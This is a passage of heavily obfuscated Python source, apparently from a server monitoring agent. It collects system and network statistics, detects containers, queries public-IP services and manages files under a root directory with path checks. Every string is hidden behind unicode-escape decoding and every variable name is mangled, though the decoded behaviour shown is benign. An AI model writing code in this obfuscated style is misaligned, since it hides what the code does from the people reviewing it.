            return any((O0_var_341.lower().startswith(O0_var_342) for O0_var_342 in [codecs.decode('\\u0063\\u003a', 'unicode_escape'), codecs.decode('\\u0064\\u003a', 'unicode_escape'), codecs.decode('\\u0065\\u003a', 'unicode_escape'), codecs.decode('\\u0066\\u003a', 'unicode_escape'), codecs.decode('\\u0067\\u003a', 'unicode_escape'), codecs.decode('\\u0068\\u003a', 'unicode_escape')]))
        import re
        if re.match(codecs.decode('\\u005e\\u005b\\u0061\\u002d\\u007a\\u0041\\u002d\\u005a\\u0030\\u002d\\u0039\\u005c\\u002e\\u005c\\u002d\\u005f\\u005d\\u002b\\u003a', 'unicode_escape'), O0_var_341) or O0_var_341.startswith(codecs.decode('\\u002f\\u002f', 'unicode_escape')):
            return True
        O0_var_343 = [codecs.decode('\\u005e\\u002f\\u0064\\u0065\\u0076\\u002f\\u0073\\u0064\\u005b\\u0061\\u002d\\u007a\\u005d\\u002b\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u002f\\u0064\\u0065\\u0076\\u002f\\u0076\\u0064\\u005b\\u0061\\u002d\\u007a\\u005d\\u002b\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u002f\\u0064\\u0065\\u0076\\u002f\\u0078\\u0076\\u0064\\u005b\\u0061\\u002d\\u007a\\u005d\\u002b\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u002f\\u0064\\u0065\\u0076\\u002f\\u006e\\u0076\\u006d\\u0065\\u005b\\u0030\\u002d\\u0039\\u005d\\u002b\\u006e\\u005b\\u0030\\u002d\\u0039\\u005d\\u002b\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u002f\\u0064\\u0065\\u0076\\u002f\\u006d\\u006d\\u0063\\u0062\\u006c\\u006b\\u005b\\u0030\\u002d\\u0039\\u005d\\u002b\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u002f\\u0064\\u0065\\u0076\\u002f\\u006d\\u0064\\u005b\\u0030\\u002d\\u0039\\u005d\\u002b\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u007a\\u0072\\u006f\\u006f\\u0074\\u002f\\u002e\\u002a\\u0024', 'unicode_escape')]
        return any((re.match(O0_var_344, O0_var_341) for O0_var_344 in O0_var_343))

    async def _get_network_stats(self) -> Dict[str, int]:
        try:
            O0_var_345 = psutil.net_io_counters(pernic=True)
            O0_var_346 = time.time()
            O0_var_347 = 0
            O0_var_348 = 0
            O0_var_349 = [codecs.decode('\\u006c\\u006f', 'unicode_escape'), codecs.decode('\\u0064\\u006f\\u0063\\u006b\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0076\\u0065\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u0062\\u0072\\u002d', 'unicode_escape'), codecs.decode('\\u0074\\u0075\\u006e', 'unicode_escape'), codecs.decode('\\u0076\\u0069\\u0072\\u0062\\u0072', 'unicode_escape')]
            for O0_var_350, O0_var_351 in O0_var_345.items():
                if any((O0_var_352 in O0_var_350 for O0_var_352 in O0_var_349)):
                    continue
                O0_var_347 += O0_var_351.bytes_recv
                O0_var_348 += O0_var_351.bytes_sent
            if SystemInfoCollector._last_network_stats[codecs.decode('\\u0072\\u0078', 'unicode_escape')] == 0:
                SystemInfoCollector._total_network_down = O0_var_347
                SystemInfoCollector._total_network_up = O0_var_348
                SystemInfoCollector._last_network_stats = {codecs.decode('\\u0072\\u0078', 'unicode_escape'): O0_var_347, codecs.decode('\\u0074\\u0078', 'unicode_escape'): O0_var_348}
                SystemInfoCollector._last_network_time = O0_var_346
                return {codecs.decode('\\u0075\\u0070', 'unicode_escape'): 0, codecs.decode('\\u0064\\u006f\\u0077\\u006e', 'unicode_escape'): 0, codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0075\\u0070', 'unicode_escape'): SystemInfoCollector._total_network_up, codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0064\\u006f\\u0077\\u006e', 'unicode_escape'): SystemInfoCollector._total_network_down}
            O0_var_353 = O0_var_346 - SystemInfoCollector._last_network_time
            O0_var_354 = 0
            O0_var_355 = 0
            if O0_var_353 > 0:
                O0_var_355 = (O0_var_347 - SystemInfoCollector._last_network_stats[codecs.decode('\\u0072\\u0078', 'unicode_escape')]) / O0_var_353
                O0_var_354 = (O0_var_348 - SystemInfoCollector._last_network_stats[codecs.decode('\\u0074\\u0078', 'unicode_escape')]) / O0_var_353
                O0_var_355 = max(0, O0_var_355)
                O0_var_354 = max(0, O0_var_354)
                SystemInfoCollector._total_network_down = O0_var_347
                SystemInfoCollector._total_network_up = O0_var_348
            SystemInfoCollector._last_network_stats = {codecs.decode('\\u0072\\u0078', 'unicode_escape'): O0_var_347, codecs.decode('\\u0074\\u0078', 'unicode_escape'): O0_var_348}
            SystemInfoCollector._last_network_time = O0_var_346
            return {codecs.decode('\\u0075\\u0070', 'unicode_escape'): int(O0_var_354), codecs.decode('\\u0064\\u006f\\u0077\\u006e', 'unicode_escape'): int(O0_var_355), codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0075\\u0070', 'unicode_escape'): SystemInfoCollector._total_network_up, codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0064\\u006f\\u0077\\u006e', 'unicode_escape'): SystemInfoCollector._total_network_down}
        except Exception as e:
            Logger.debug(codecs.decode('\\u0070\\u0073\\u0075\\u0074\\u0069\\u006c\\u0020\\u6309\\u7f51\\u5361\\u7edf\\u8ba1\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 14)
            return {codecs.decode('\\u0075\\u0070', 'unicode_escape'): 0, codecs.decode('\\u0064\\u006f\\u0077\\u006e', 'unicode_escape'): 0, codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0075\\u0070', 'unicode_escape'): 0, codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0064\\u006f\\u0077\\u006e', 'unicode_escape'): 0}

    async def _get_tcp_connections(self) -> int:
        try:
            if platform.system() == codecs.decode('\\u0057\\u0069\\u006e\\u0064\\u006f\\u0077\\u0073', 'unicode_escape'):
                O0_var_356 = await asyncio.to_thread(subprocess.run, [codecs.decode('\\u006e\\u0065\\u0074\\u0073\\u0074\\u0061\\u0074', 'unicode_escape'), codecs.decode('\\u002d\\u006e', 'unicode_escape'), codecs.decode('\\u002d\\u0070', 'unicode_escape'), codecs.decode('\\u0074\\u0063\\u0070', 'unicode_escape')], capture_output=True, text=True, timeout=5)
                return len([O0_var_357 for O0_var_357 in O0_var_356.stdout.split(codecs.decode('\\u000a', 'unicode_escape')) if codecs.decode('\\u0045\\u0053\\u0054\\u0041\\u0042\\u004c\\u0049\\u0053\\u0048\\u0045\\u0044', 'unicode_escape') in O0_var_357])
            O0_var_358 = psutil.net_connections(kind=codecs.decode('\\u0074\\u0063\\u0070', 'unicode_escape'))
            return len([O0_var_359 for O0_var_359 in O0_var_358 if O0_var_359.status == codecs.decode('\\u0045\\u0053\\u0054\\u0041\\u0042\\u004c\\u0049\\u0053\\u0048\\u0045\\u0044', 'unicode_escape')])
        except Exception as e:
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u0054\\u0043\\u0050\\u8fde\\u63a5\\u6570\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 12)
            return 0

    async def _get_udp_connections(self) -> int:
        try:
            if platform.system() == codecs.decode('\\u0057\\u0069\\u006e\\u0064\\u006f\\u0077\\u0073', 'unicode_escape'):
                O0_var_360 = await asyncio.to_thread(subprocess.run, [codecs.decode('\\u006e\\u0065\\u0074\\u0073\\u0074\\u0061\\u0074', 'unicode_escape'), codecs.decode('\\u002d\\u006e', 'unicode_escape'), codecs.decode('\\u002d\\u0070', 'unicode_escape'), codecs.decode('\\u0075\\u0064\\u0070', 'unicode_escape')], capture_output=True, text=True, timeout=5)
                return len([O0_var_361 for O0_var_361 in O0_var_360.stdout.split(codecs.decode('\\u000a', 'unicode_escape')) if codecs.decode('\\u0055\\u0044\\u0050', 'unicode_escape') in O0_var_361 and O0_var_361.strip()])
            return len(psutil.net_connections(kind=codecs.decode('\\u0075\\u0064\\u0070', 'unicode_escape')))
        except Exception as e:
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u0055\\u0044\\u0050\\u8fde\\u63a5\\u6570\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 12)
            return 0

    def _get_linux_distribution(self) -> Dict[str, str]:
        try:
            if platform.system() == codecs.decode('\\u004c\\u0069\\u006e\\u0075\\u0078', 'unicode_escape') and os.path.exists(codecs.decode('\\u002f\\u0065\\u0074\\u0063\\u002f\\u006f\\u0073\\u002d\\u0072\\u0065\\u006c\\u0065\\u0061\\u0073\\u0065', 'unicode_escape')):
                with open(codecs.decode('\\u002f\\u0065\\u0074\\u0063\\u002f\\u006f\\u0073\\u002d\\u0072\\u0065\\u006c\\u0065\\u0061\\u0073\\u0065', 'unicode_escape'), codecs.decode('\\u0072', 'unicode_escape')) as O0_var_362:
                    O0_var_363 = O0_var_362.read()
                O0_var_364, O0_var_365 = (codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape'), codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape'))
                for O0_var_366 in O0_var_363.split(codecs.decode('\\u000a', 'unicode_escape')):
                    if O0_var_366.startswith(codecs.decode('\\u0049\\u0044\\u003d', 'unicode_escape')):
                        O0_var_364 = O0_var_366.replace(codecs.decode('\\u0049\\u0044\\u003d', 'unicode_escape'), codecs.decode('', 'unicode_escape')).replace(codecs.decode('\\u0022', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
                    elif O0_var_366.startswith(codecs.decode('\\u0056\\u0045\\u0052\\u0053\\u0049\\u004f\\u004e\\u005f\\u0049\\u0044\\u003d', 'unicode_escape')):
                        O0_var_365 = O0_var_366.replace(codecs.decode('\\u0056\\u0045\\u0052\\u0053\\u0049\\u004f\\u004e\\u005f\\u0049\\u0044\\u003d', 'unicode_escape'), codecs.decode('', 'unicode_escape')).replace(codecs.decode('\\u0022', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
                return {codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_364, codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_365}
        except Exception:
            pass
        return {codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape'), codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape')}

    def _get_virtualization(self) -> str:

        def try_read(O0_var_367: str) -> str:
            try:
                if os.path.exists(O0_var_367):
                    with open(O0_var_367, codecs.decode('\\u0072', 'unicode_escape'), encoding=codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), errors=codecs.decode('\\u0069\\u0067\\u006e\\u006f\\u0072\\u0065', 'unicode_escape')) as O0_var_368:
                        return O0_var_368.read()
            except Exception:
                pass
            return codecs.decode('', 'unicode_escape')
        if platform.system() != codecs.decode('\\u004c\\u0069\\u006e\\u0075\\u0078', 'unicode_escape'):
            return codecs.decode('\\u004e\\u006f\\u006e\\u0065', 'unicode_escape')
        try:
            if os.path.exists(codecs.decode('\\u002f\\u002f\\u002e\\u0064\\u006f\\u0063\\u006b\\u0065\\u0072\\u0065\\u006e\\u0076', 'unicode_escape')):
                return codecs.decode('\\u0044\\u006f\\u0063\\u006b\\u0065\\u0072', 'unicode_escape')
            if os.path.exists(codecs.decode('\\u002f\\u0072\\u0075\\u006e\\u002f\\u002e\\u0063\\u006f\\u006e\\u0074\\u0061\\u0069\\u006e\\u0065\\u0072\\u0065\\u006e\\u0076', 'unicode_escape')):
                return codecs.decode('\\u0050\\u006f\\u0064\\u006d\\u0061\\u006e', 'unicode_escape')
            O0_var_369 = try_read(codecs.decode('\\u002f\\u0070\\u0072\\u006f\\u0063\\u002f\\u0031\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape')).lower()
            if codecs.decode('\\u0064\\u006f\\u0063\\u006b\\u0065\\u0072', 'unicode_escape') in O0_var_369 or codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0061\\u0069\\u006e\\u0065\\u0072\\u0064', 'unicode_escape') in O0_var_369:
                return codecs.decode('\\u0044\\u006f\\u0063\\u006b\\u0065\\u0072', 'unicode_escape')
            elif codecs.decode('\\u006b\\u0075\\u0062\\u0065\\u0070\\u006f\\u0064\\u0073', 'unicode_escape') in O0_var_369:
                return codecs.decode('\\u004b\\u0075\\u0062\\u0065\\u0072\\u006e\\u0065\\u0074\\u0065\\u0073', 'unicode_escape')
            elif codecs.decode('\\u006c\\u0078\\u0063', 'unicode_escape') in O0_var_369:
                return codecs.decode('\\u004c\\u0058\\u0043', 'unicode_escape')
            O0_var_369 = try_read(codecs.decode('\\u002f\\u0070\\u0072\\u006f\\u0063\\u002f\\u0073\\u0065\\u006c\\u0066\\u002f\\u006d\\u006f\\u0075\\u006e\\u0074\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'))
            if codecs.decode('\\u002f\\u0064\\u006f\\u0063\\u006b\\u0065\\u0072\\u002f\\u0063\\u006f\\u006e\\u0074\\u0061\\u0069\\u006e\\u0065\\u0072\\u0073\\u002f', 'unicode_escape') in O0_var_369 or codecs.decode('\\u0077\\u006f\\u0072\\u006b\\u0064\\u0069\\u0072\\u003d\\u002f\\u0076\\u0061\\u0072\\u002f\\u006c\\u0069\\u0062\\u002f\\u0064\\u006f\\u0063\\u006b\\u0065\\u0072', 'unicode_escape') in O0_var_369:
                return codecs.decode('\\u0044\\u006f\\u0063\\u006b\\u0065\\u0072', 'unicode_escape')
            elif codecs.decode('\\u002f\\u0070\\u006f\\u0064\\u0073\\u002f', 'unicode_escape') in O0_var_369 or codecs.decode('\\u006b\\u0075\\u0062\\u0065\\u006c\\u0065\\u0074', 'unicode_escape') in O0_var_369:
                return codecs.decode('\\u004b\\u0075\\u0062\\u0065\\u0072\\u006e\\u0065\\u0074\\u0065\\u0073', 'unicode_escape')
            if codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0061\\u0069\\u006e\\u0065\\u0072\\u003d\\u006c\\u0078\\u0063', 'unicode_escape') in try_read(codecs.decode('\\u002f\\u0070\\u0072\\u006f\\u0063\\u002f\\u0031\\u002f\\u0065\\u006e\\u0076\\u0069\\u0072\\u006f\\u006e', 'unicode_escape')):
                return codecs.decode('\\u004c\\u0058\\u0043', 'unicode_escape')
            O0_var_369 = try_read(codecs.decode('\\u002f\\u0070\\u0072\\u006f\\u0063\\u002f\\u0063\\u0070\\u0075\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'))
            if codecs.decode('\\u0051\\u0045\\u004d\\u0055', 'unicode_escape') in O0_var_369 or codecs.decode('\\u004b\\u0056\\u004d', 'unicode_escape') in O0_var_369:
                return codecs.decode('\\u0051\\u0045\\u004d\\u0055', 'unicode_escape')
        except Exception as e:
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u865a\\u62df\\u5316\\u4fe1\\u606f\\u5931\\u8d25\\u0028\\u975e\\u81f4\\u547d\\u0029\\u003a\\u0020', 'unicode_escape') + str(e), 11)
        return codecs.decode('\\u004e\\u006f\\u006e\\u0065', 'unicode_escape')

    async def _get_public_ip_v4(self) -> Optional[str]:
        O0_var_370 = [codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0061\\u0070\\u0069\\u002e\\u0069\\u0070\\u0069\\u0066\\u0079\\u002e\\u006f\\u0072\\u0067', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0069\\u0063\\u0061\\u006e\\u0068\\u0061\\u007a\\u0069\\u0070\\u002e\\u0063\\u006f\\u006d', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0063\\u0068\\u0065\\u0063\\u006b\\u0069\\u0070\\u002e\\u0061\\u006d\\u0061\\u007a\\u006f\\u006e\\u0061\\u0077\\u0073\\u002e\\u0063\\u006f\\u006d', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0069\\u0066\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067\\u002e\\u006d\\u0065\\u002f\\u0069\\u0070', 'unicode_escape')]
        for O0_var_371 in O0_var_370:
            try:
                O0_var_372 = await self._fetch_ip(O0_var_371)
                if O0_var_372 and self._is_valid_ipv4(O0_var_372):
                    return O0_var_372
            except Exception:
                continue
        return None

    async def _get_public_ip_v6(self) -> Optional[str]:
        O0_var_373 = [codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0061\\u0070\\u0069\\u0036\\u002e\\u0069\\u0070\\u0069\\u0066\\u0079\\u002e\\u006f\\u0072\\u0067', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0069\\u0063\\u0061\\u006e\\u0068\\u0061\\u007a\\u0069\\u0070\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')]
        for O0_var_374 in O0_var_373:
            try:
                O0_var_375 = await self._fetch_ip(O0_var_374)
                if O0_var_375 and self._is_valid_ipv6(O0_var_375):
                    return O0_var_375
            except Exception:
                continue
        return None

    async def _fetch_ip(self, O0_var_376: str) -> str:
        O0_var_377 = aiohttp.ClientTimeout(total=5)
        async with aiohttp.ClientSession(timeout=O0_var_377) as O0_var_378:
            async with O0_var_378.get(O0_var_376, headers={codecs.decode('\\u0075\\u0073\\u0065\\u0072\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'): Config.AGENT_VERSION}) as response:
                if response.status == 200:
                    return (await response.text()).strip()
                raise Exception(codecs.decode('\\u0048\\u0054\\u0054\\u0050\\u0020', 'unicode_escape') + str(response.status))

    def _is_valid_ipv4(self, O0_var_379: str) -> bool:
        try:
            socket.inet_pton(socket.AF_INET, O0_var_379)
            return True
        except socket.error:
            return False

    def _is_valid_ipv6(self, O0_var_380: str) -> bool:
        try:
            O0_var_381 = ipaddress.IPv6Address(O0_var_380.split(codecs.decode('\\u0025', 'unicode_escape'))[0])
        except (ipaddress.AddressValueError, ValueError):
            return False
        if O0_var_381.ipv4_mapped is not None:
            return False
        return O0_var_381.is_global and (not O0_var_381.is_multicast)
import shutil
import stat
import hashlib
import mimetypes
import base64
import json
import zipfile
from pathlib import Path, PurePosixPath
from datetime import datetime, timezone
from typing import List, Dict, Optional, Union
from fastapi import HTTPException, status, UploadFile
from croniter import croniter
_FILE_ERROR_REASONS = {errno.EROFS: codecs.decode('\\u0072\\u0065\\u0061\\u0064\\u005f\\u006f\\u006e\\u006c\\u0079\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d', 'unicode_escape'), errno.EACCES: codecs.decode('\\u0070\\u0065\\u0072\\u006d\\u0069\\u0073\\u0073\\u0069\\u006f\\u006e\\u005f\\u0064\\u0065\\u006e\\u0069\\u0065\\u0064', 'unicode_escape'), errno.EPERM: codecs.decode('\\u0070\\u0065\\u0072\\u006d\\u0069\\u0073\\u0073\\u0069\\u006f\\u006e\\u005f\\u0064\\u0065\\u006e\\u0069\\u0065\\u0064', 'unicode_escape'), errno.ENOTDIR: codecs.decode('\\u006e\\u006f\\u0074\\u005f\\u0061\\u005f\\u0064\\u0069\\u0072\\u0065\\u0063\\u0074\\u006f\\u0072\\u0079', 'unicode_escape'), errno.EEXIST: codecs.decode('\\u0066\\u0069\\u006c\\u0065\\u005f\\u0065\\u0078\\u0069\\u0073\\u0074\\u0073', 'unicode_escape'), errno.ENOENT: codecs.decode('\\u006e\\u006f\\u0074\\u005f\\u0066\\u006f\\u0075\\u006e\\u0064', 'unicode_escape'), errno.ENOSPC: codecs.decode('\\u006e\\u006f\\u005f\\u0073\\u0070\\u0061\\u0063\\u0065', 'unicode_escape')}

def _file_error_reason(O0_var_382) -> str:
    O0_var_383 = set()
    while O0_var_382 is not None and id(O0_var_382) not in O0_var_383:
        O0_var_383.add(id(O0_var_382))
        O0_var_384 = _FILE_ERROR_REASONS.get(getattr(O0_var_382, codecs.decode('\\u0065\\u0072\\u0072\\u006e\\u006f', 'unicode_escape'), None))
        if O0_var_384:
            return O0_var_384
        O0_var_382 = O0_var_382.__cause__ or O0_var_382.__context__
    return codecs.decode('\\u0075\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape')

def _file_batch_result(total: int, O0_var_385: int, O0_var_386: List[Dict[str, str]]) -> dict:
    if total > 0 and O0_var_385 == total:
        O0_var_387, O0_var_388 = (codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('', 'unicode_escape'))
    elif total == 0:
        O0_var_387, O0_var_388 = (codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u004e\\u006f\\u0020\\u006f\\u0070\\u0065\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e\\u0073\\u0020\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'))
    elif O0_var_385 == 0:
        O0_var_387, O0_var_388 = (codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0041\\u006c\\u006c\\u0020', 'unicode_escape') + str(total) + codecs.decode('\\u0020\\u006f\\u0070\\u0065\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e\\u0073\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'))
    else:
        O0_var_387, O0_var_388 = (codecs.decode('\\u0070\\u0061\\u0072\\u0074\\u0069\\u0061\\u006c', 'unicode_escape'), str(total - O0_var_385) + codecs.decode('\\u0020\\u006f\\u0066\\u0020', 'unicode_escape') + str(total) + codecs.decode('\\u0020\\u006f\\u0070\\u0065\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e\\u0073\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'))
    O0_var_389 = {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): O0_var_387, codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): total, codecs.decode('\\u0073\\u0075\\u0063\\u0063\\u0065\\u0073\\u0073', 'unicode_escape'): O0_var_385}
    if O0_var_388:
        O0_var_389[codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape')] = O0_var_388
    O0_var_389[codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074\\u0073', 'unicode_escape')] = O0_var_386
    return O0_var_389

class FileOperationError(HTTPException):
    codecs.decode('\\u6587\\u4ef6\\u5199\\u5165\\u5931\\u8d25\\u003b\\u0020\\u72ec\\u7acb\\u5f02\\u5e38\\u5904\\u7406\\u5668\\u4fdd\\u7559\\u0020\\u0065\\u0072\\u0072\\u006e\\u006f\\u0020\\u8bed\\u4e49\\u002c\\u0020\\u4e0d\\u6539\\u53d8\\u5176\\u4ed6\\u0020\\u0048\\u0054\\u0054\\u0050\\u0045\\u0078\\u0063\\u0065\\u0070\\u0074\\u0069\\u006f\\u006e\\u3002', 'unicode_escape')

    def __init__(self, message: str, O0_var_390: Exception, status_code: int=500):
        super().__init__(status_code=status_code, detail=message)
        self.reason = _file_error_reason(O0_var_390)

class _ZipSourceReadError(Exception):
    pass

class FileManager:
    codecs.decode('\\u000a\\u0020\\u0020\\u0020\\u0020\\u6587\\u4ef6\\u7ba1\\u7406\\u5668\\u0020\\u002d\\u0020\\u5c01\\u88c5\\u6240\\u6709\\u6587\\u4ef6\\u002f\\u76ee\\u5f55\\u64cd\\u4f5c\\u000a\\u0020\\u0020\\u0020\\u0020\\u5b89\\u5168\\u7279\\u6027\\u003a\\u0020\\u8def\\u5f84\\u6821\\u9a8c\\u3001\\u6743\\u9650\\u68c0\\u67e5\\u3001\\u5ba1\\u8ba1\\u65e5\\u5fd7\\u3001\\u5206\\u5757\\u4e0a\\u4f20\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    def __init__(self, root: str, max_upload: int=104857600, chunk_size: int=20971520, audit: bool=True):
        self.O0_fn_110 = Path(root).resolve()
        self.max_upload = max_upload
        self.chunk_size = chunk_size
        self.audit = audit
        self.chunk_dir = self.O0_fn_110 / codecs.decode('\\u002e\\u0070\\u0072\\u006f\\u0078\\u0079\\u005f\\u0063\\u0068\\u0075\\u006e\\u006b\\u0073', 'unicode_escape')
        self.chunk_dir.mkdir(exist_ok=True)

    def _audit(self, O0_var_391: str, path: str, O0_var_392: str, O0_var_393: dict=None):
        if self.audit:
            O0_var_394 = {codecs.decode('\\u0074\\u0073', 'unicode_escape'): datetime.utcnow().isoformat(), codecs.decode('\\u0061\\u0063\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_391, codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): path, codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074', 'unicode_escape'): O0_var_392, **(O0_var_393 or {})}
            if os.getenv(codecs.decode('\\u0044\\u0045\\u0042\\u0055\\u0047', 'unicode_escape'), codecs.decode('\\u0066\\u0061\\u006c\\u0073\\u0065', 'unicode_escape')).lower() == codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape'):
                Logger.debug(codecs.decode('\\U0001f4dd\\u0020\\u005b\\u0041\\u0055\\u0044\\u0049\\u0054\\u005d\\u0020', 'unicode_escape') + str(json.dumps(O0_var_394, ensure_ascii=False)))

    def _safe_path(self, O0_var_395: str) -> Path:
        O0_var_395 = (O0_var_395 or codecs.decode('\\u002e', 'unicode_escape')).strip()
        O0_var_396 = Path(O0_var_395)
        if not O0_var_396.is_absolute():
            O0_var_396 = self.O0_fn_110 / O0_var_396
        O0_var_396 = O0_var_396.resolve()
        try:
            O0_var_396.relative_to(self.O0_fn_110)
        except ValueError:
            raise HTTPException(status_code=403, detail=codecs.decode('\\u0041\\u0063\\u0063\\u0065\\u0073\\u0073\\u0020\\u0064\\u0065\\u006e\\u0069\\u0065\\u0064\\u003a\\u0020\\u0027', 'unicode_escape') + str(O0_var_395) + codecs.decode('\\u0027\\u0020\\u006f\\u0075\\u0074\\u0073\\u0069\\u0064\\u0065\\u0020\\u0072\\u006f\\u006f\\u0074\\u0020\\u0027', 'unicode_escape') + str(self.O0_fn_110) + codecs.decode('\\u0027', 'unicode_escape'))
        return O0_var_396

    def _validate_parent_directory(self, target: Path):
        O0_var_397 = target.parent
        while O0_var_397 != self.O0_fn_110 and (not O0_var_397.exists()) and (O0_var_397.parent != O0_var_397):
            O0_var_397 = O0_var_397.parent
        if O0_var_397.exists() and (not O0_var_397.is_dir()):
            raise NotADirectoryError(errno.ENOTDIR, codecs.decode('\\u0050\\u0061\\u0072\\u0065\\u006e\\u0074\\u0020\\u0070\\u0061\\u0074\\u0068\\u0020\\u0069\\u0073\\u0020\\u006e\\u006f\\u0074\\u0020\\u0061\\u0020\\u0064\\u0069\\u0072\\u0065\\u0063\\u0074\\u006f\\u0072\\u0079', 'unicode_escape'), str(O0_var_397))

    def _replace_file_atomic(self, target: Path, O0_var_398):
        O0_var_399 = target.with_name(codecs.decode('\\u002e', 'unicode_escape') + str(target.name) + codecs.decode('\\u002e', 'unicode_escape') + str(secrets.token_hex(8)) + codecs.decode('\\u002e\\u0075\\u0070\\u006c\\u006f\\u0061\\u0064', 'unicode_escape'))
        try:
            try:
                O0_var_400 = os.open(O0_var_399, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 384)
            except OSError as exc:
                if exc.errno not in (errno.EACCES, errno.EPERM):
                    raise
                with open(target, codecs.decode('\\u0077\\u0062', 'unicode_escape')) as O0_var_401:
                    O0_var_398(O0_var_401)
                return
            with os.fdopen(O0_var_400, codecs.decode('\\u0077\\u0062', 'unicode_escape')) as O0_var_402:
                O0_var_398(O0_var_402)
            if target.exists():
                try:
                    os.chmod(O0_var_399, target.stat().st_mode & 511)
                except OSError:
                    pass
            else:
                try:
                    os.chmod(O0_var_399, 420)
                except OSError:
                    pass
            try:
                os.replace(O0_var_399, target)
            except PermissionError:
                for O0_var_403 in range(3):
                    time.sleep(0.15)
                    try:
                        os.replace(O0_var_399, target)
                        break
                    except PermissionError:
                        continue
                else:
                    with open(target, codecs.decode('\\u0077\\u0062', 'unicode_escape')) as O0_var_404, open(O0_var_399, codecs.decode('\\u0072\\u0062', 'unicode_escape')) as O0_var_405:
                        shutil.copyfileobj(O0_var_405, O0_var_404, 1024 * 1024)
        finally:
            if O0_var_399.exists():
                try:
                    O0_var_399.unlink()
                except OSError:
                    pass

    def _format_info(self, path: Path) -> dict:
        try:
            O0_var_406 = path.lstat() if path.is_symlink() else path.stat()
